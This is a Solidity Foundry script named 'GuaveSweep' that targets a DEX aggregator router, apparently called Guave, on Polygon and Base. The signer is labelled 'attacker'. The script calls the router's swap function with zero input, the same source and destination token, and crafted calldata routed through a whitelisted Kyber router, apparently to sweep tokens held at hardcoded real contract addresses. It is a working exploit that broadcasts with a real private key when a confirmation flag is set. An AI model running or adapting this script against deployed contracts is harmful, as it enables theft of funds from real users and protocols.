// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import {Script, console2} from "forge-std/Script.sol";

interface IERC20S {
    function balanceOf(address) external view returns (uint256);
}
interface IGuaveRouterS {
    function swap(address router, address srcToken, uint256 srcAmount, address dstToken, uint8 tier, bytes calldata swapCalldata) external payable returns (uint256 dstAmount);
    function tierFees(uint8) external view returns (uint256);
    function whitelistedRouters(address) external view returns (bool);
    function owner() external view returns (address);
}

contract GuaveSweep is Script {
    address constant KYBER = 0x6131B5fae19EA4f9D964eAc0408E4408b66337b5;
    address constant POLY_ROUTER = 0x00d257E6B67370F4CfF49fE25d6c1A2e3DA452f6;
    address constant BASE_ROUTER = 0x94583743e729377367ccF6B7cC5a973A62be9e99;
    address constant BASE_SANTA = 0xBE5f0E1de25b5031f6a8Ba2b3eD94A1079954CA3;

    function _polyTokens() internal pure returns (address[] memory t) {
        t = new address[](5);
        t[0] = 0xfB106B267d23A037893509E361275DCea6f55266; // EVAA
        t[1] = 0x3504C1Bb5D78aC46C2FeFD3F70703a57c0D14Bc0; // BEAT
        t[2] = 0x1Dd051CDb0e60e28ddc47EA2278285E43F4Df681; // GENESIS
        t[3] = 0xC098fF539Aa6354860D3D26753c673217B258D68; // AI
        t[4] = 0x000E82652A3c0eA435E2fC67B436afB33E60F000; // SUT
    }

    function run() external {
        // Safety: only use real PRIVATE_KEY when explicit CONFIRM_BROADCAST=YES is set.
        // Otherwise use a dummy key so even an accidental --broadcast cannot move real funds.
        uint256 pk = 1;
        bool confirmed = false;
        string memory confirm = vm.envOr("CONFIRM_BROADCAST", string(""));
        if (keccak256(bytes(confirm)) == keccak256(bytes("YES"))) {
            pk = vm.envUint("PRIVATE_KEY");
            confirmed = true;
        }
        address attacker = vm.addr(pk);
        if (!confirmed) vm.deal(attacker, 1 ether); // dry-run simulation only
        uint256 chainid = block.chainid;
        address router;
        if (chainid == 137) router = POLY_ROUTER;
        else if (chainid == 8453) router = BASE_ROUTER;
        else revert("Unsupported chain: use Polygon (137) or Base (8453)");

        require(IGuaveRouterS(router).whitelistedRouters(KYBER), "Kyber router not whitelisted");
        uint256 fee = IGuaveRouterS(router).tierFees(0);
        require(fee > 0, "tier0 fee unset");
        (bool ok, ) = KYBER.staticcall(hex"8da5cb5b"); // owner() harmless view
        require(ok, "Kyber owner() view failed");
        console2.log("chainid", chainid);
        console2.log("router", router);
        console2.log("attacker", attacker);
        console2.log("tier0 fee wei", fee);

        vm.startBroadcast(pk);
        if (chainid == 137) {
            address[] memory toks = _polyTokens();
            for (uint256 i; i < toks.length; i++) {
                uint256 held = IERC20S(toks[i]).balanceOf(router);
                console2.log("token", toks[i]);
                console2.log("router balance", held);
                if (held > 0) {
                    IGuaveRouterS(router).swap{value: fee}(KYBER, toks[i], 0, toks[i], 0, hex"8da5cb5b");
                }
            }
        } else {
            uint256 held = IERC20S(BASE_SANTA).balanceOf(router);
            console2.log("token", BASE_SANTA);
            console2.log("router balance", held);
            if (held > 0) {
                IGuaveRouterS(router).swap{value: fee}(KYBER, BASE_SANTA, 0, BASE_SANTA, 0, hex"8da5cb5b");
            }
        }
        vm.stopBroadcast();
    }
}
